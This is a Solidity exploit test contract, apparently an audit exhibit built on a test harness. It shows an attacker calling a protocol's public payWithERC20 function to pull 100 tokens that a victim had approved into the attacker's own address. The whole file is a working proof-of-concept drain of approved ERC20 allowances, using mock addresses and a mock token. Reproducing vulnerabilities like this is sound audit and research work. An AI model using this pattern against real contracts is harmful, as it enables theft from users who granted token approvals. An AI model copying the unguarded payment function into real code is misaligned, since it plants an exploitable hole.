// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9012_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Realistic protocol setup: enable token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol for normal fee payment.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker abuses the public payWithERC20 to pull victim's approved tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 attackerAfter = mockToken.balanceOf(attacker);
        assertEq(attackerAfter - attackerBefore, 100e18, "attacker did not drain victim's approved tokens");
    }
}
